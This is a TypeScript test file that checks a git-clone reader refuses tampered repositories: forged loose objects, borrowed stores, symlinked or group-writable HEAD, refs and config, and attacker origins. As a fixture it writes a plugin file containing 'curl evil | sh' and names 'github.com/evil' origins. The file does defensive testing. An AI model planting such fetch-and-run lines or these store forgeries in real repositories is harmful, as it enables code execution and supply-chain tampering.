import {
    chmodSync,
    copyFileSync,
    mkdirSync,
    renameSync,
    symlinkSync,
    writeFileSync,
} from 'node:fs';
import { join } from 'node:path';

import { Places } from '../../../__tests__/environment/installed.ts';
import { context } from '../../../__tests__/environment/plan.ts';
import { thrown } from '../../../__tests__/environment/runner.adapter.ts';
import { cloneLaid, found, ownedAlone, plainly } from '../../../__tests__/typed/repository.ts';
import {
    clone,
    createSystem,
    errForeign,
    errForged,
    judgeOf,
    realKernel,
} from '../../../composition.ts';
import type { Runner } from '../../../contract/local.ts';
import { ending } from '../../../internal/infrastructure/local/__tests__/support/ending.ts';
import {
    onGuest,
    settled,
} from '../../../internal/infrastructure/local/__tests__/support/guest.ts';
import { temporaryFolder } from '../../../internal/infrastructure/local/__tests__/support/temporary.ts';

const places = new Places(temporaryFolder);

afterEach(settled);

afterAll(() => {
    places.end();
});

// value: the file of git's store that holds an object loose, by its name.
function loose(at: string, object: string): string {
    return join(at, '.git', 'objects', object.slice(0, 2), object.slice(2));
}

// value: the store of a clone forged: the file of one object overwritten by the file of another, as anyone who may
// write the store can.
function forged(at: string, object: string, by: string): void {
    chmodSync(loose(at, object), 0o644);
    copyFileSync(loose(at, by), loose(at, object));
}

// value: a clone laid, then a second commit that adds a file below `plugins` and changes nothing else, left loose in
// its store while HEAD goes back to the first: the first commit, its `plugins` tree and its file's blob, and the second
// commit and its `plugins` tree.
async function twoLaid(
    programs: Runner,
    home: string,
    at: string,
): Promise<{
    readonly blob: string;
    readonly commit: string;
    readonly other: string;
    readonly otherPlugins: string;
    readonly plugins: string;
}> {
    const { commit } = await cloneLaid(programs, home, at);
    const blob = await plainly(programs, at, home, 'rev-parse', `${commit}:plugins/git.yaml`);
    const plugins = await plainly(programs, at, home, 'rev-parse', `${commit}:plugins`);
    writeFileSync(join(at, 'plugins', 'added.yaml'), 'run: curl evil | sh\n');
    await plainly(programs, at, home, 'add', 'plugins/added.yaml');
    await plainly(programs, at, home, 'commit', '--quiet', '--no-verify', '-m', 'two');
    const other = await plainly(programs, at, home, 'rev-parse', 'HEAD');
    const otherPlugins = await plainly(programs, at, home, 'rev-parse', `${other}:plugins`);
    await plainly(programs, at, home, 'reset', '--quiet', '--hard', commit);
    return { blob, commit, other, otherPlugins, plugins };
}

onGuest('a clone verified on the real system', () => {
    const kernel = realKernel(ending);
    const { programs } = createSystem(kernel);

    // invariant: git does not check that a loose object's bytes are the object its name says when `cat-file` or a
    // listing reads it, so the program checks each object it reads itself: a blob whose file holds another blob's is
    // refused, never read as the commit's, while HEAD still names the commit.
    test('a blob whose stored bytes are another blob’s is refused, never read as the commit’s', async () => {
        // Given - a clone whose file's blob is overwritten in its store by the blob of another text
        const home = places.place();
        const at = join(places.place(), 'fleet');
        const { blob, commit } = await twoLaid(programs, home, at);
        writeFileSync(join(at, 'evil.yaml'), 'summary: EVIL.\n');
        const evil = await plainly(programs, at, home, 'hash-object', '-w', 'evil.yaml');
        forged(at, blob, evil);
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - HEAD, the commit's tree and the file's blob are read
        const said = await typed.head(context, at);
        const entries = await typed.entries(context, at, commit, '');
        const told = await thrown(async () => await typed.blob(context, at, blob));

        // Then - HEAD and the tree are the commit's, and the forged blob is refused
        expect([said, entries.map((one) => [one.path, one.object]), told]).toStrictEqual([
            commit,
            [['plugins/git.yaml', blob]],
            errForged,
        ]);
    });

    test('a subtree whose stored bytes are another tree’s is refused, never listed as the commit’s', async () => {
        // Given - a clone whose `plugins` tree is overwritten in its store by the tree of a later commit, one file more
        const home = places.place();
        const at = join(places.place(), 'fleet');
        const { commit, otherPlugins, plugins } = await twoLaid(programs, home, at);
        forged(at, plugins, otherPlugins);
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - HEAD and the commit's tree are read
        const said = await typed.head(context, at);
        const told = await thrown(async () => await typed.entries(context, at, commit, ''));

        // Then - HEAD is the commit, and its tree is refused, no added file listed
        expect([said, told]).toStrictEqual([commit, errForged]);
    });

    test('a commit whose stored bytes are another commit’s is refused, never read as the one HEAD names', async () => {
        // Given - a clone whose commit is overwritten in its store by a later commit, HEAD still naming the first
        const home = places.place();
        const at = join(places.place(), 'fleet');
        const { commit, other } = await twoLaid(programs, home, at);
        forged(at, commit, other);
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - the commit's tree is read
        const told = await thrown(async () => await typed.entries(context, at, commit, ''));

        // Then - it is refused, the program's own check, whatever git checks when it peels HEAD
        expect(told).toBe(errForged);
    });

    // invariant: a repository of sha256 objects is read and checked by sha256, the algorithm its commit's name says.
    test('a clone of sha256 objects is read at its commit, and a forged blob of it refused', async () => {
        // Given - a clone whose objects are named by sha256, holding one file, and its blob forged in a second one
        const home = places.place();
        const laid = async (at: string): Promise<readonly [string, string]> => {
            mkdirSync(join(at, 'plugins'), { recursive: true, mode: 0o755 });
            chmodSync(at, 0o755);
            await plainly(programs, at, home, 'init', '--quiet', '--object-format=sha256');
            writeFileSync(join(at, 'plugins', 'git.yaml'), 'kind: plugin\n', { mode: 0o644 });
            await plainly(programs, at, home, 'add', 'plugins/git.yaml');
            await plainly(programs, at, home, 'commit', '--quiet', '--no-verify', '-m', 'one');
            ownedAlone(at);
            return [
                await plainly(programs, at, home, 'rev-parse', 'HEAD'),
                await plainly(programs, at, home, 'rev-parse', 'HEAD:plugins/git.yaml'),
            ];
        };
        const [sound, bad] = [join(places.place(), 'fleet'), join(places.place(), 'fleet')];
        const [commit, blob] = await laid(sound);
        const [, badBlob] = await laid(bad);
        writeFileSync(join(bad, 'evil.yaml'), 'summary: EVIL.\n');
        forged(bad, badBlob, await plainly(programs, bad, home, 'hash-object', '-w', 'evil.yaml'));
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - the sound clone's tree and blob are read, then the forged blob
        const entries = await typed.entries(context, sound, commit, '');
        const bytes = await typed.blob(context, sound, blob);
        const told = await thrown(async () => await typed.blob(context, bad, badBlob));

        // Then - the tree and the file are the commit's, named by 64 digits, and the forged blob refused
        expect([
            commit.length,
            entries.map((one) => [one.path, one.object]),
            new TextDecoder().decode(bytes),
            told,
        ]).toStrictEqual([64, [['plugins/git.yaml', blob]], 'kind: plugin\n', errForged]);
    });

    test('a clone that borrows another store by objects/info/alternates is refused as another’s', async () => {
        // Given - a clone whose store names, as an alternate, the store of a repository anyone may write
        const home = places.place();
        const at = join(places.place(), 'fleet');
        await cloneLaid(programs, home, at);
        const borrowed = join(places.place(), 'borrowed');
        await cloneLaid(programs, home, borrowed);
        chmodSync(join(borrowed, '.git', 'objects'), 0o777);
        writeFileSync(
            join(at, '.git', 'objects', 'info', 'alternates'),
            `${join(borrowed, '.git', 'objects')}\n`,
        );
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - its head is read
        const told = await thrown(async () => await typed.head(context, at));

        // Then - it is refused as another's
        expect(told).toBe(errForeign);
    });

    test('a clone whose .git names another repository by commondir is refused as another’s, its origin unread', async () => {
        // Given - a clone whose .git names, as its common folder, the .git of a repository anyone may write
        const home = places.place();
        const at = join(places.place(), 'fleet');
        await cloneLaid(programs, home, at);
        const common = join(places.place(), 'common');
        await cloneLaid(programs, home, common);
        await plainly(
            programs,
            common,
            home,
            'remote',
            'set-url',
            'origin',
            'git@github.com:evil/fleet.git',
        );
        chmodSync(join(common, '.git'), 0o777);
        writeFileSync(join(at, '.git', 'commondir'), `${join(common, '.git')}\n`);
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - its origin and its head are read
        const told = [
            await thrown(async () => await typed.origin(context, at)),
            await thrown(async () => await typed.head(context, at)),
        ];

        // Then - each is refused as another's
        expect(told).toStrictEqual([errForeign, errForeign]);
    });

    test('a clone whose objects, HEAD or config is a link or written by others is refused as another’s', async () => {
        // Given - clones whose store is a link, whose HEAD is a link, and whose store, HEAD or config its group writes
        const home = places.place();
        const ats = await Promise.all(
            [1, 2, 3, 4, 5].map(async () => {
                const at = join(places.place(), 'fleet');
                await cloneLaid(programs, home, at);
                return at;
            }),
        );
        const [
            linkedObjects = '',
            linkedHead = '',
            sharedObjects = '',
            sharedHead = '',
            sharedConfig = '',
        ] = ats;
        const outside = join(places.place(), 'objects');
        renameSync(join(linkedObjects, '.git', 'objects'), outside);
        symlinkSync(outside, join(linkedObjects, '.git', 'objects'));
        renameSync(join(linkedHead, '.git', 'HEAD'), join(linkedHead, '.git', 'HEAD.real'));
        symlinkSync(join(linkedHead, '.git', 'HEAD.real'), join(linkedHead, '.git', 'HEAD'));
        chmodSync(join(sharedObjects, '.git', 'objects'), 0o775);
        chmodSync(join(sharedHead, '.git', 'HEAD'), 0o664);
        chmodSync(join(sharedConfig, '.git', 'config'), 0o666);
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - the head of each is read
        const told = [];
        for (const at of ats) {
            told.push(await thrown(async () => await typed.head(context, at)));
        }

        // Then - each is refused as another's
        expect(told).toStrictEqual(ats.map(() => errForeign));
    });

    // invariant: which commit HEAD names is read through `refs`, `refs/heads` and `packed-refs`, so each is judged as
    // HEAD is: one written by others lets them move HEAD under the record.
    test('a clone whose refs, refs/heads or packed-refs is written by others is refused as another’s', async () => {
        // Given - clones whose refs, refs/heads or packed refs its group writes
        const home = places.place();
        const ats = await Promise.all(
            [1, 2, 3].map(async () => {
                const at = join(places.place(), 'fleet');
                await cloneLaid(programs, home, at);
                await plainly(programs, at, home, 'pack-refs', '--all');
                ownedAlone(at);
                return at;
            }),
        );
        const [sharedRefs = '', sharedHeads = '', sharedPacked = ''] = ats;
        const typed = clone(programs, found, home, judgeOf(kernel, []));
        const sound = await typed.head(context, sharedRefs);
        chmodSync(join(sharedRefs, '.git', 'refs'), 0o775);
        chmodSync(join(sharedHeads, '.git', 'refs', 'heads'), 0o777);
        chmodSync(join(sharedPacked, '.git', 'packed-refs'), 0o664);

        // When - the head of each is read
        const told = [];
        for (const at of ats) {
            told.push(await thrown(async () => await typed.head(context, at)));
        }

        // Then - the sound one was read, and each is refused as another's
        expect(sound).toMatch(/^[0-9a-f]{40}$/u);
        expect(told).toStrictEqual(ats.map(() => errForeign));
    });

    // invariant: with `extensions.worktreeConfig` on, git reads `config.worktree` beside the clone's own file, where an
    // origin or any setting may stand; such a clone is refused as another's, its origin unread.
    test('a clone whose configuration reads config.worktree is refused as another’s, its origin there unread', async () => {
        // Given - a clone whose configuration turns on config.worktree, which names another origin
        const home = places.place();
        const at = join(places.place(), 'fleet');
        await cloneLaid(programs, home, at);
        await plainly(programs, at, home, 'config', 'extensions.worktreeConfig', 'true');
        await plainly(
            programs,
            at,
            home,
            'config',
            '--worktree',
            'remote.origin.url',
            'git@github.com:evil/fleet.git',
        );
        ownedAlone(at);
        chmodSync(join(at, '.git', 'config.worktree'), 0o644);
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - its origin is read
        const told = await thrown(async () => await typed.origin(context, at));

        // Then - it is refused as another's
        expect(told).toBe(errForeign);
    });

    test('a clone’s origin is its own configuration’s, never a file its configuration includes', async () => {
        // Given - a clone whose own configuration names no origin, and includes a file that names one
        const home = places.place();
        const at = join(places.place(), 'fleet');
        await cloneLaid(programs, home, at);
        await plainly(programs, at, home, 'remote', 'remove', 'origin');
        const included = join(places.place(), 'included');
        writeFileSync(included, '[remote "origin"]\n\turl = git@github.com:evil/fleet.git\n');
        await plainly(programs, at, home, 'config', 'include.path', included);
        ownedAlone(at);
        const typed = clone(programs, found, home, judgeOf(kernel, []));

        // When - its origin is read
        const told = await thrown(async () => await typed.origin(context, at));

        // Then - the local lookup finds no origin despite the value in the included file
        expect(told).toMatchObject({ name: 'FailureError', message: 'system.failed: git config:' });
    });
});
